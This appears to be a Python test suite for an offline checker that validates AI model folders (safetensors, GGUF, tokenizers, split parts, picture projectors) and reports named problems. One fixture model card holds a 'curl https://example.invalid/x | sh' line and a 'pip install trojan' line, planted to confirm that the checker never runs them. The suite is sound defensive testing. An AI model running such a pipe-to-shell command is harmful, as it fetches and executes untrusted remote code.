"""Compatibility doctor on made-up model folders, offline. Each case is one DNA V6 row (FLEX-xx / VIS-xx): a bounded
reader that never runs anything from the folder, gives every problem with its code, and writes no private paths or secrets."""
import json, os, pathlib, runpy, struct, sys, tempfile, time

here = pathlib.Path.cwd()
D = runpy.run_path(str(here / 'doctor.py'))
SUP = dict(lm=['qwen3', 'llama'], vlm=['qwen3_vl'])
P = pathlib.Path


def st(path, tensors=None, pad=b'', raw_header=None):
    """A safetensors file. tensors: {name: (dtype, shape)}; offsets are laid out one after another."""
    tensors = tensors or {'w': ('F32', [16])}
    header, at = {}, 0
    for n, (dt, shape) in tensors.items():
        count = 1
        for d in shape: count *= d
        size = count * D['ST_DTYPES'][dt]; header[n] = dict(dtype=dt, shape=shape, data_offsets=[at, at + size]); at += size
    h = json.dumps(raw_header if raw_header is not None else header).encode()
    path.write_bytes(struct.pack('<Q', len(h)) + h + b'\0' * (at if raw_header is None else 0) + pad)


def good(folder, **cfg):
    folder.mkdir(parents=True)
    (folder / 'config.json').write_text(json.dumps(dict(dict(model_type='qwen3', architectures=['Qwen3ForCausalLM'], eos_token_id=2), **cfg)))
    (folder / 'tokenizer.json').write_text(json.dumps(dict(added_tokens=[dict(id=2, content='</s>')], model={})))
    (folder / 'tokenizer_config.json').write_text(json.dumps(dict(eos_token='</s>', chat_template='{{ messages }}')))
    (folder / 'README.md').write_text('---\nlicense: apache-2.0\n---\n# A small model\n')
    st(folder / 'model.safetensors')
    return folder


def codes(r, level=None): return [f['code'] for f in r['findings'] if level in (None, f['level'])]
def ok(name): print('ok  ', name)


def gguf(path, tensors=1, kvs=None, arch='llama', claim_tensors=None, claim_kvs=None, offset=0, cut=None, more=(), names=None, drop=(), kind=0, dims=(4,), step=32):
    """A small GGUF: `tensors` blocks of four 32-bit numbers. more: further metadata (key, value); drop: keys left out;
    kind, dims, step, offset: the type, shape and place of the tensors, for damaged ones."""
    s = lambda x: struct.pack('<Q', len(x.encode())) + x.encode()
    def value(v):
        if isinstance(v, str): return struct.pack('<I', 8) + s(v)
        if isinstance(v, bool): return struct.pack('<I?', 7, v)
        if isinstance(v, list): return struct.pack('<IIQ', 9, 8 if isinstance(v[0], str) else 5, len(v)) + b''.join(s(x) if isinstance(x, str) else struct.pack('<i', x) for x in v)
        return struct.pack('<II', 4, v)
    meta = {'general.architecture': arch, 'general.alignment': 32, 'general.file_type': 0, 'tokenizer.ggml.model': 'gpt2', 'tokenizer.ggml.tokens': ['a', 'b', 'c'],
            'tokenizer.ggml.scores': [0, 0, 0], 'tokenizer.chat_template': '{{ x }}', **dict(more)}
    kv = kvs if kvs is not None else [s(k) + value(v) for k, v in meta.items() if k not in drop and v is not None]
    names = names or ['t%d' % i for i in range(tensors)]; tensors = len(names)
    body = b'GGUF' + struct.pack('<I', 3) + struct.pack('<Q', claim_tensors if claim_tensors is not None else tensors) + \
        struct.pack('<Q', claim_kvs if claim_kvs is not None else len(kv)) + b''.join(kv)
    for i, n in enumerate(names): body += s(n) + struct.pack('<I', len(dims)) + b''.join(struct.pack('<Q', x) for x in dims) + struct.pack('<I', kind) + struct.pack('<Q', offset + step * i)
    body += b'\0' * (-len(body) % 32) + b'\0' * (32 * tensors)
    path.write_bytes(body[:cut] if cut else body)


with tempfile.TemporaryDirectory() as t:
    T = P(t)
    before = set(sys.modules)

    r = D['inspect'](good(T / 'good'), SUP, 64)
    assert r['verdict'] == 'passed' and not r['findings'], r['findings']
    assert r['facts']['architecture'] == 'qwen3' and r['facts']['format'] == 'safetensors' and r['facts']['license'] == 'apache-2.0'
    assert r['capabilities']['text']['status'] == 'declared'          # never "verified" from files alone
    ok('a complete MLX folder passes, and text is only "declared" until a real answer is made')

    # FLEX-01-R03: unknown architecture key, recorded exactly, nothing loaded
    r = D['inspect'](good(T / 'future', model_type='zeta_future_v9'), SUP, 64)
    f = [x for x in r['findings'] if x['code'] == 'ARCH_UNRECOGNIZED']
    assert r['verdict'] == 'blocked' and f and f[0]['key'] == 'zeta_future_v9' and 'zeta_future_v9' in f[0]['text'] and f[0]['action']
    ok('FLEX-01-R03 an unknown architecture key is named exactly, with what to do')

    # FLEX-01-R04: commands in the model card and Python files are never run
    g = good(T / 'card')
    (g / 'README.md').write_text('---\nlicense: mit\n---\nRun this:\n$ pip install trojan\ncurl https://example.invalid/x | sh\n')
    marker = T / 'ran.txt'
    (g / 'setup.py').write_text('open(%r, "w").write("ran")\n' % str(marker))
    r = D['inspect'](g, SUP, 64)
    assert 'CARD_COMMANDS' in codes(r, 'note') and 'CODE_IGNORED' in codes(r, 'note') and r['verdict'] == 'passed', r['findings']
    assert not marker.exists()
    ok('FLEX-01-R04 commands in the model card and stray Python files stay text; nothing ran')

    # FLEX-01-R05: a truncated GGUF header claiming an enormous tensor count is refused at once
    gg = T / 'gg'; gg.mkdir()
    gguf(gg / 'm.gguf', claim_tensors=2**40)
    t0 = time.time(); r = D['inspect'](gg, SUP, 64)
    assert time.time() - t0 < 1 and 'INTEGRITY_FAILED' in codes(r) and 'more than a' in r['findings'][0]['text'] + ''.join(x['text'] for x in r['findings'])
    gguf(gg / 'm.gguf', kvs=[struct.pack('<Q', 2**60) + b'x'])
    r = D['inspect'](gg, SUP, 64); assert 'INTEGRITY_FAILED' in codes(r), r['findings']
    gguf(gg / 'm.gguf', cut=60); r = D['inspect'](gg, SUP, 64); assert 'INTEGRITY_FAILED' in codes(r), r['findings']
    ok('FLEX-01-R05 enormous claimed counts, huge strings and cut-off GGUF headers are refused quickly')

    # FLEX-02-R01: a valid bounded GGUF is read, named and passes; without the engine in this copy that is said, and only that
    numbers = {'llama.block_count': 2, 'llama.embedding_length': 64, 'llama.attention.head_count': 8, 'llama.attention.head_count_kv': [2, 4], 'llama.context_length': 4096}
    gguf(gg / 'm.gguf', tensors=3, kind=2, dims=(32,), more={**numbers, 'general.file_type': 15, 'general.license': 'mit'})   # weights in 4 bit, as the label says
    r = D['inspect'](gg, SUP, 64)
    assert r['verdict'] == 'passed' and not r['findings'] and r['facts']['architecture'] == 'llama' and r['facts']['format'] == 'GGUF', r
    assert r['facts']['quantization'] == dict(bits=4, mode='Q4_K_M') and r['facts']['license'] == 'mit' and r['facts']['file'] == 'm.gguf'
    n = r['facts']['gguf']; assert (n['layers'], n['embedding'], n['heads'], n['kv_heads'], n['head_size'], n['context'], n['parts'], n['template']) == (2, 64, 8, 4, 8, 4096, 1, True), n
    assert r['capabilities']['text']['status'] == 'declared' and 'llama.cpp' in r['scope'] and 'Q4_K_M' in D['markdown'](r)
    r = D['inspect'](gg, dict(SUP, gguf=False), 64)
    assert codes(r, 'blocker') == ['ENGINE_MISSING'] and r['capabilities']['text']['status'] == 'unsupported'
    ok('FLEX-02-R01 a valid GGUF passes, with its architecture, compression and sizes; ENGINE_MISSING only when the engine is not there')

    # Damage inside one file: each is found from the header against the file size, with nothing loaded
    size = (gg / 'm.gguf').stat().st_size
    def refused(words, code='INTEGRITY_FAILED', at=gg, **kw):
        if kw: gguf(gg / 'm.gguf', **kw)
        r = D['inspect'](at, SUP, 64); said = ' '.join(x['text'] for x in r['findings'])
        assert r['verdict'] == 'blocked' and code in codes(r, 'blocker') and words in said, (words, r['findings'])
        return r
    refused('beyond the end', tensors=2, offset=10**9)
    gguf(gg / 'm.gguf', tensors=3); whole = (gg / 'm.gguf').read_bytes(); assert D['inspect'](gg, SUP, 64)['verdict'] == 'passed'
    (gg / 'm.gguf').write_bytes(whole[:-16]); assert D['inspect'](gg, SUP, 64)['verdict'] == 'passed'   # only the padding after the last tensor
    (gg / 'm.gguf').write_bytes(whole[:-17]); refused('cut off')                                        # one byte of a tensor
    refused('where another one belongs', tensors=2, step=0)
    refused('where another one belongs', tensors=2, step=48)
    refused('twice', names=['w', 'w'])
    refused('number type 31', kind=31)
    refused('number type 77', kind=77)
    refused('overflows 64-bit', dims=(2**40, 2**40))
    refused('rows of 4 numbers', kind=12)
    refused('dimensions', dims=(1, 1, 1, 1, 4))
    refused('no tokenizer', drop=['tokenizer.ggml.model'])
    refused('no weights', tensors=0)
    refused('alignment', more={'general.alignment': 24})
    (gg / 'm.gguf').write_bytes(b'GGML' + whole[4:]); refused('signature')
    (gg / 'm.gguf').write_bytes(whole[:4] + struct.pack('>I', 3) + whole[8:]); refused('version')
    ok('a cut-off file, overlapping or misplaced tensors, unknown number types, overflow, no tokenizer and no weights are each refused')

    # What it is: unknown architecture, not a chat model, an addition to a model, no template
    r = refused('zeta_future_v9', 'ARCH_UNRECOGNIZED', arch='zeta_future_v9'); assert r['findings'][0]['key'] == 'zeta_future_v9'
    refused('does not name its architecture', 'ARCH_UNRECOGNIZED', drop=['general.architecture'])
    refused('does not answer messages', 'NOT_A_MODEL', arch='nomic-bert')
    refused('addition to a model (adapter)', 'NOT_A_MODEL', more={'general.type': 'adapter'})
    refused('addition to a model (mmproj)', 'NOT_A_MODEL', arch='clip', more={'general.type': 'mmproj'})
    gguf(gg / 'm.gguf', drop=['tokenizer.chat_template']); r = D['inspect'](gg, SUP, 64)
    assert codes(r) == ['TEMPLATE_MISSING', 'LICENSE_UNKNOWN'] and r['verdict'] == 'attention'
    gguf(gg / 'm.gguf'); r = D['inspect'](gg, SUP, 0.001); assert codes(r, 'blocker') == ['MEMORY_ADMISSION_DENIED']
    ok('unsupported architectures, models that do not chat, additions to a model and a missing template are named')

    # A model in parts: all there, one missing, a part of another model, a copy, a renamed part
    sp = T / 'split'; sp.mkdir(); part = lambda i, n=3: sp / ('m-%05d-of-%05d.gguf' % (i, n))
    def parts(**odd):
        for f in sp.iterdir(): f.unlink()
        for i in (1, 2, 3):
            kw = dict(names=['p%d.a' % i, 'p%d.b' % i], more={'split.no': i - 1, 'split.count': 3, 'split.tensors.count': 6}, drop=[] if i == 1 else ['general.architecture', 'tokenizer.ggml.model', 'tokenizer.chat_template'])
            gguf(part(i), **{**kw, **odd.get('p%d' % i, {})})
    parts(); r = D['inspect'](sp, SUP, 64)
    assert r['verdict'] == 'passed' and r['facts']['file'] == part(1).name and r['facts']['gguf']['parts'] == 3 and r['facts']['gguf']['tensors'] == 6, r['findings']
    assert r['facts']['weights_bytes'] == sum(f.stat().st_size for f in sp.iterdir())
    for pick in (1, 3):   # choosing any part of it means the whole model; other files in that folder are not looked at
        gguf(sp / 'other.gguf'); r = D['inspect'](part(pick), SUP, 64); assert r['verdict'] == 'passed' and r['facts']['file'] == part(1).name and r['facts']['files'] == 3 and r['folder'] == part(pick).name
    refused('2 GGUF models', 'SEVERAL_MODELS', at=sp); (sp / 'other.gguf').unlink()
    part(2).unlink(); r = refused('1 of 3 parts missing: ' + part(2).name, 'COMPANION_MISSING', at=sp); assert codes(r, 'blocker') == ['COMPANION_MISSING']
    r = refused(part(2).name, 'COMPANION_MISSING', at=part(3))
    parts(); part(3).write_bytes(part(2).read_bytes()); refused('says inside that it is part 2 of 3', at=sp)
    parts(p2=dict(names=['z'], more={'split.no': 1, 'split.count': 3, 'split.tensors.count': 9})); refused('do not belong together', at=sp)
    parts(p2=dict(names=['p1.a', 'x'])); refused('repeats tensor p1.a', at=sp)
    parts(p2=dict(more={'split.no': 1, 'split.count': 4, 'split.tensors.count': 6})); refused('part 2 of 4', at=sp)
    parts(); part(3).write_bytes(part(3).read_bytes()[:-40]); refused(part(3).name + ' places a tensor beyond the end', at=sp)
    parts(); whole = part(1).read_bytes(); one = T / 'renamed.gguf'; one.write_bytes(whole); refused('part 1 of 3 of a split model', 'COMPANION_MISSING', at=one)
    ok('a split model needs every part, each in its own place and from the same model; choosing one part chooses all')

    # Several models, a picture part beside a model, one file chosen in a full folder
    many = T / 'many'; many.mkdir(); gguf(many / 'a-Q4.gguf'); gguf(many / 'b-Q8.gguf'); (many / 'README.md').write_text('x')
    refused('a-Q4.gguf, b-Q8.gguf', 'SEVERAL_MODELS', at=many)
    r = D['inspect'](many / 'b-Q8.gguf', SUP, 64); assert r['verdict'] == 'passed' and r['folder'] == 'b-Q8.gguf' and r['facts']['files'] == 1
    (many / 'a-Q4.gguf').unlink(); gguf(many / 'mmproj.gguf', arch='clip', more={'general.type': 'mmproj'})
    r = D['inspect'](many, SUP, 64); assert r['verdict'] == 'passed' and r['facts']['file'] == 'b-Q8.gguf' and r['capabilities']['pictures']['status'] == 'unsupported'
    ok('a folder with several models asks for one file; a picture part beside a model is named and not used')

    # A picture part: recognised by what is inside it, paired only by kind and width, refused with the reason otherwise
    pair = T / 'pair'; pair.mkdir(); QWEN = {'general.architecture': 'qwen3vl', 'qwen3vl.embedding_length': 2560}; EYE = {'general.type': 'mmproj', 'general.name': 'Q', 'clip.has_vision_encoder': True, 'clip.projector_type': 'qwen3vl_merger', 'clip.vision.projection_dim': 2560}
    def eye(name='mmproj-F16.gguf', kind=1, **change): gguf(pair / name, arch='clip', kind=kind, more={**EYE, **change}, drop=['tokenizer.ggml.model', 'tokenizer.chat_template'])
    def pictures(at=pair): r = D['inspect'](at, SUP, 64); assert r['verdict'] == 'passed' and r['capabilities']['text']['status'] == 'declared', r['findings']; return r['capabilities'].get('pictures'), r['facts'].get('projector'), r
    gguf(pair / 'model-Q4.gguf', arch='qwen3vl', more=QWEN); c, p, _ = pictures(); assert c['status'] == 'unsupported' and 'none is beside it' in c['why'] and p is None
    alone = _['facts']['weights_bytes']; eye(); size = (pair / 'mmproj-F16.gguf').stat().st_size
    for at in (pair, pair / 'model-Q4.gguf'):   # the folder, or the model file alone
        c, p, r = pictures(at); assert c['status'] == 'declared' and 'only if the model then recognises' in c['why'] and 'not been tested with a real' in c['why'] and p == dict(file='mmproj-F16.gguf', kind='qwen3vl_merger', bytes=size) and r['facts']['weights_bytes'] == alone + size
    for change, says in (({'clip.projector_type': 'gemma3'}, 'another kind of model (it is of type "gemma3", and this model needs qwen3vl_merger)'), ({'clip.vision.projection_dim': 4096}, 'another size (its width is 4096, that of this model is 2560)'), ({'clip.vision.projection_dim': None}, 'do not say which size'),
                         ({'clip.has_vision_encoder': None}, 'not for pictures'), ({'clip.projector_type': None}, 'type "unknown"')):
        eye(**change); c, p, r = pictures(); assert c['status'] == 'unsupported' and says in c['why'] and p is None and 'PROJECTOR_REFUSED' in codes(r) and r['facts']['weights_bytes'] == alone, (says, c)
    eye(); whole = (pair / 'mmproj-F16.gguf').read_bytes(); (pair / 'mmproj-F16.gguf').write_bytes(whole[:-28])
    for at in (pair, pair / 'model-Q4.gguf'): c, p, r = pictures(at); assert c['status'] == 'unsupported' and 'cut off' in c['why'] and p is None
    eye(); eye('full-mmproj.gguf', 0); assert pictures()[1]['file'] == 'mmproj-F16.gguf'   # the same part in two number formats: the smaller usual one
    eye('full-mmproj.gguf', 0, **{'general.name': 'Another model'}); c, p, _ = pictures(); assert 'not certain which one' in c['why'] and p is None
    (pair / 'full-mmproj.gguf').unlink(); eye('eyes.gguf'); (pair / 'mmproj-F16.gguf').unlink(); assert pictures()[1]['file'] == 'eyes.gguf' and pictures(pair / 'model-Q4.gguf')[1] is None   # beside a single file only one that is named so
    (pair / 'eyes.gguf').unlink(); eye(); (pair / 'model-Q4.gguf').unlink(); gguf(pair / 'model-Q4.gguf', more={'llama.embedding_length': 2560}); c, p, _ = pictures(); assert 'knows no picture part for models of type "llama"' in c['why'] and p is None
    ok('a picture part is paired by kind and width; a wrong, missing, damaged or uncertain one is refused with the reason, and text still works')

    # FLEX-02-R02: an index naming a missing shard; a numbered shard set with a gap
    s = good(T / 'shards'); (s / 'model.safetensors').unlink()
    st(s / 'model-00001-of-00003.safetensors', {'a': ('F16', [4])}); st(s / 'model-00003-of-00003.safetensors', {'c': ('F16', [4])})
    (s / 'model.safetensors.index.json').write_text(json.dumps(dict(weight_map={'a': 'model-00001-of-00003.safetensors', 'b': 'model-00002-of-00003.safetensors', 'c': 'model-00003-of-00003.safetensors', 'zz': 'model-00001-of-00003.safetensors'})))
    r = D['inspect'](s, SUP, 64)
    txt = ' '.join(x['text'] for x in r['findings'])
    assert codes(r, 'blocker').count('COMPANION_MISSING') == 1 and '1 of 3 weight shards missing: model-00002-of-00003.safetensors' in txt, r['findings']
    assert txt.count('model-00002-of-00003.safetensors') == 1                       # named once, not again by the index check
    assert 'INTEGRITY_FAILED' in codes(r) and 'zz' in txt               # the index names a tensor its file does not hold
    ok('FLEX-02-R02 a missing shard is named, and an index naming a tensor its file lacks is caught')
    # The index of mlx-community/Qwen3-VL-4B-Instruct-4bit is that of the larger model it was packed from: no file it names was ever there, and the whole model is in model.safetensors
    s = good(T / 'oldindex'); (s / 'model.safetensors.index.json').write_text(json.dumps(dict(weight_map={'x': 'model-00001-of-00002.safetensors', 'y': 'model-00002-of-00002.safetensors'}))); r = D['inspect'](s, SUP, 64)
    assert 'INDEX_IGNORED' in codes(r, 'note') and 'COMPANION_MISSING' not in codes(r) and r['verdict'] == 'passed', r['findings']
    st(s / 'model-00001-of-00002.safetensors', {'x': ('F16', [4])}); assert 'COMPANION_MISSING' in codes(D['inspect'](s, SUP, 64), 'blocker')   # one of them is there: then the other one is missing
    (s / 'model-00001-of-00002.safetensors').unlink(); (s / 'model.safetensors').rename(s / 'other.safetensors'); assert 'COMPANION_MISSING' in codes(D['inspect'](s, SUP, 64), 'blocker')
    ok('an index left over from another packing does not make a whole model incomplete')

    # FLEX-02-R03: offsets beyond the file, 64-bit overflow, overlap, truncated, padded
    bad = good(T / 'offsets')
    cases = {
        'overflow': dict(raw_header={'w': dict(dtype='F32', shape=[2**40, 2**40], data_offsets=[0, 4])}),
        'beyond': dict(raw_header={'w': dict(dtype='F32', shape=[4], data_offsets=[0, 16])}),
        'overlap': dict(raw_header={'a': dict(dtype='F32', shape=[4], data_offsets=[0, 16]), 'b': dict(dtype='F32', shape=[4], data_offsets=[8, 24])}),
        'dtype': dict(raw_header={'w': dict(dtype='Q9', shape=[1], data_offsets=[0, 1])}),
        'padded': dict(pad=b'x'),
    }
    for name, kw in cases.items():
        st(bad / 'model.safetensors', **kw)
        if name in ('overlap',): (bad / 'model.safetensors').write_bytes((bad / 'model.safetensors').read_bytes() + b'\0' * 24)
        r = D['inspect'](bad, SUP, 64)
        assert r['verdict'] == 'blocked' and 'INTEGRITY_FAILED' in codes(r), (name, r['findings'])
    st(bad / 'model.safetensors', raw_header={'w': dict(dtype='F32', shape=[2**40, 2**40], data_offsets=[0, 4])})
    assert 'overflows 64-bit' in D['inspect'](bad, SUP, 64)['findings'][0]['text']
    (bad / 'model.safetensors').write_bytes(struct.pack('<Q', 2**62) + b'{}')
    assert 'does not fit the file' in D['inspect'](bad, SUP, 64)['findings'][0]['text']
    ok('FLEX-02-R03 overflowing sizes, offsets past the end, overlaps, unknown types and padding are each refused')

    # FLEX-02-R04: the tokenizer removed
    n = good(T / 'notok'); (n / 'tokenizer.json').unlink()
    r = D['inspect'](n, SUP, 64)
    assert 'COMPANION_MISSING' in codes(r, 'blocker') and 'tokenizer' in r['findings'][0]['text'].lower()
    ok('FLEX-02-R04 a missing tokenizer is a named problem')

    # FLEX-02-R05: end token numbered differently in tokenizer and config
    m = good(T / 'mismatch', eos_token_id=7)
    r = D['inspect'](m, SUP, 64)
    assert codes(r) == ['TOKENIZER_MISMATCH'] and r['verdict'] == 'attention' and '</s>' in r['findings'][0]['text']
    ok('FLEX-02-R05 a different special-token mapping is a warning that names the token and both numbers')

    # FLEX-04-R04 / VIS-02-T02: a picture model without its processor: pictures are not enabled
    v = good(T / 'vision', model_type='qwen3_vl', vision_config=dict(depth=2))
    r = D['inspect'](v, SUP, 64)
    assert 'VISION_INCOMPLETE' in codes(r, 'blocker') and r['capabilities']['pictures']['status'] == 'unsupported'
    (v / 'preprocessor_config.json').write_text('{}')
    r = D['inspect'](v, SUP, 64)
    assert r['verdict'] == 'passed' and r['capabilities']['pictures']['status'] == 'declared'
    ok('FLEX-04-R04 / VIS-02-T02 no picture processor, no pictures; with it, pictures are only "declared" until tested')

    # Code the model asks for; pickle files; memory; no template; damaged or hostile JSON
    c = good(T / 'code')
    (c / 'tokenizer_config.json').write_text(json.dumps(dict(eos_token='</s>', chat_template='x', auto_map={'AutoTokenizer': 'tok.Tok'})))
    (c / 'tok.py').write_text('raise SystemExit')
    r = D['inspect'](c, SUP, 64); assert 'CUSTOM_CODE' in codes(r, 'blocker') and 'tokenizer_config.json' in r['findings'][0]['text']
    pk = T / 'pickle'; pk.mkdir(); (pk / 'pytorch_model.bin').write_bytes(b'\x80\x04')
    r = D['inspect'](pk, SUP, 64); assert codes(r) == ['UNSAFE_FORMAT']
    both = good(T / 'both'); (both / 'pytorch_model.bin').write_bytes(b'\x80\x04')
    r = D['inspect'](both, SUP, 64); assert codes(r) == ['PICKLE_IGNORED'] and r['verdict'] == 'passed'
    big = good(T / 'big'); st(big / 'model.safetensors', {'w': ('F32', [2**18])})
    r = D['inspect'](big, SUP, 0.001); assert 'MEMORY_ADMISSION_DENIED' in codes(r, 'blocker')
    nt = good(T / 'notemplate'); (nt / 'tokenizer_config.json').write_text(json.dumps(dict(eos_token='</s>')))
    r = D['inspect'](nt, SUP, 64); assert codes(r) == ['TEMPLATE_MISSING'] and r['verdict'] == 'attention'
    deep = good(T / 'deep'); (deep / 'config.json').write_text('[' * 200000 + ']' * 200000)
    r = D['inspect'](deep, SUP, 64); assert 'CONFIG_INVALID' in codes(r, 'blocker')
    sub = good(T / 'sub'); (sub / 'model.safetensors').rename(sub / 'adapters.safetensors')
    r = D['inspect'](sub, SUP, 64); assert codes(r, 'blocker') == ['WEIGHTS_MISPLACED'] and 'adapters.safetensors' in r['findings'][0]['text'], r['findings']
    none = T / 'empty'; none.mkdir(); assert codes(D['inspect'](none, SUP, 64)) == ['FORMAT_UNKNOWN']
    assert codes(D['inspect'](T / 'nowhere', SUP, 64)) == ['FOLDER_UNREADABLE']
    ok('code a model asks for, pickle-only weights, too little memory, no template, deeply nested JSON, empty and missing folders')

    # VIS-14-T03 / FLEX-15-R01: the report holds no private path and no config secrets
    sec = good(T / 'secret', hf_token='hf_' + 'S' * 34, note='/Users/somebody/private/thing')
    (sec / 'config.json').write_text(json.dumps(dict(model_type='zeta_future_v9', hf_token='hf_' + 'S' * 34, note='/Users/somebody/private/thing')))
    r = D['inspect'](sec, SUP, 64)
    text = json.dumps(r) + D['markdown'](r)
    assert str(T) not in text and 'hf_' not in text and '/Users/' not in text, text[:400]
    assert '# DENBOX AI compatibility report' in D['markdown'](r) and 'ARCH_UNRECOGNIZED' in D['markdown'](r)
    ok('VIS-14-T03 the report and its saved text carry no private path and no secret from the folder')

    # every code has fixed advice; the doctor itself opened no network or process modules
    assert all(f['action'] for f in r['findings'])
    new = set(sys.modules) - before
    assert not new & {'socket', 'subprocess', 'urllib.request', 'http.client', 'ssl'}, new & {'socket', 'subprocess', 'urllib.request', 'http.client', 'ssl'}
    ok('no network or process module was loaded by checking')

    # The licence as the model card writes it
    lic = good(T / 'licence')
    for head, want in (('license: mit', 'mit'), ('license: "mit"  # ours', 'mit'), ('license:\n- apache-2.0\nlanguage: en', 'apache-2.0'), ('license:\n  - mit\n  - apache-2.0', 'mit, apache-2.0'), ('license: [mit, gemma]', 'mit, gemma'),
                       ('license:\nlanguage: en', None), ('license: ""', None), ('language: en', None), ('license: other\nlicense_name: llama3', 'llama3'), ('license: other', 'other'), ('license_name: x', None)):
        for end in ('\n', '\r\n'):
            (lic / 'README.md').write_bytes(('---\n%s\n---\n# Model\n' % head).replace('\n', end).encode()); r = D['inspect'](lic, SUP, 64)
            assert r['facts']['license'] == want and ('LICENSE_UNKNOWN' in codes(r)) == (want is None), (head, r['facts']['license'], codes(r))
    ok('a licence is read from its own line or list, and an empty one is said to be missing')

    # Memory: the limit that applies now, only the weights that are loaded, and the figure that was compared
    big = good(T / 'copies'); st(big / 'consolidated.safetensors', {'w': ('F32', [2**20])}); assert D['inspect'](big, SUP, 64)['facts']['weights_bytes'] == 64
    big = good(T / 'large'); st(big / 'model.safetensors', {'w': ('F32', [2**20])}); G = D['inspect'].__globals__; real = G['safetensors_header']; G['safetensors_header'] = lambda p: (real(p)[0], 33 * 2**30, None)
    r = D['inspect'](big, SUP, 48, room=43); assert r['verdict'] == 'passed', r['findings']
    r = D['inspect'](big, SUP, 48); assert codes(r, 'blocker') == ['MEMORY_ADMISSION_DENIED'] and 'about 39.4 GB' in r['findings'][0]['text'] and 'plans with 38.4 GB' in r['findings'][0]['text'], r['findings']
    assert codes(D['inspect'](big, SUP, 48, room=8), 'blocker') == ['MEMORY_ADMISSION_DENIED'] and '38.4 GB' in D['inspect'](big, SUP, 48, room=8)['findings'][0]['text']; G['safetensors_header'] = real
    ok('a raised memory limit counts here too, and a refusal names the memory that was planned')

    # Import goes through the doctor: a blocked folder is refused with the whole report; a good one is used (linked, not copied)
    os.chdir(T)
    M = runpy.run_path(str(here / 'models.py')); M['estimate'].__globals__['memory_gb'] = lambda: 48   # the same Mac everywhere: the result must not depend on the one that runs this test
    try: M['import_folder'](T / 'shards', SUP); raise SystemExit('blocked folder imported')
    except M['DoctorBlocked'] as e:
        assert e.report['verdict'] == 'blocked' and codes(e.report, 'blocker') == ['COMPANION_MISSING', 'INTEGRITY_FAILED'] and isinstance(e, M['HubError'])
    assert not P('models/registry.json').exists()
    key = M['import_folder'](T / 'card', SUP)          # stray .py, nothing asks for it: allowed now, and still never run
    assert M['registry']()[key]['path'] == str((T / 'card').resolve()) and not marker.exists()
    # the limit and the weights that count are the same in the hub; the sizes are made up, the files are small
    I = M['import_folder'].__globals__; seen, real = [], M['doctor']()['inspect']; I['doctor']()['inspect'] = lambda *a: seen.append(a) or real(*a); C = I['compatibility']; I['compatibility'] = lambda i, s, c, ceiling=None: seen.append((i, ceiling)) or C(i, s, c, ceiling)
    key = M['import_folder'](T / 'copies', SUP, 43 * 1024); assert seen[0][4] == 43 and seen[1][1] == 43 * 1024 and M['registry']()[key]['size'] == (T / 'copies/model.safetensors').stat().st_size, seen
    os.chdir(here)
    ok('importing uses the doctor: refused with the full report, or linked without copying')
print('PASS compatibility doctor: bounded reading, every problem named with what to do, nothing run, nothing private in the report')
